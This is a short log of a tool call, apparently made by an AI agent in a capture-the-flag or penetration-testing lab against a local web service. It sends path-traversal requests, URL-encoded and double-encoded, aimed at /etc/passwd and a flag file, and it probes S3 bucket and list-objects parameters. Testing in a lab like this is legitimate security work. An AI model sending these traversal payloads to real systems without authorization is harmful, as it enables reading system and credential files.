# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"trav_depth3","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2f..%2fetc%2fpasswd"},"reason":"三层穿越读 /etc/passwd","tool_name":"do_http_request"},{"identifier":"trav_double_enc","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/%252e%252e%252fflag.txt"},"reason":"双重编码穿越","tool_name":"do_http_request"},{"identifier":"bucket_param","params":{"method":"GET","query":{"bucket":"gold"},"url":"http://127.0.0.1:32995/api/s3/front_image_1.jpeg"},"reason":"测试 bucket 查询参数","tool_name":"do_http_request"},{"identifier":"s3_gold_index","params":{"method":"GET","query":{"list-type":"2","prefix":""},"url":"http://127.0.0.1:32995/api/s3/"},"reason":"测试 S3 list-objects 参数","tool_name":"do_http_request"}],"identifier":"s3_variants"}
```

